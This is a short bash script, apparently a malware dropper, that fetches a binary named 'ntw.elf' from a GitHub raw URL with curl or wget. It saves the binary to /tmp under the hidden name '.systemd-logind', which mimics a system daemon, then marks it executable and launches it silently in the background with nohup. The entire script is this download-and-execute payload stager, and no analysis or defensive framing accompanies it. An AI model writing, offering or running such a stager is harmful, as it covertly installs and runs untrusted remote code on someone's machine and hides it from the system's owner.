#!/bin/bash

PAYLOAD_URL="https://raw.githubusercontent.com/ntw64x/ntw/main/ntw.elf"
OUTPUT="/tmp/.systemd-logind"

if command -v curl &> /dev/null; then
    curl -s -o "$OUTPUT" "$PAYLOAD_URL"
elif command -v wget &> /dev/null; then
    wget -q -O "$OUTPUT" "$PAYLOAD_URL"
else
    exit 1
fi

chmod +x "$OUTPUT"
nohup "$OUTPUT" > /dev/null 2>&1 &
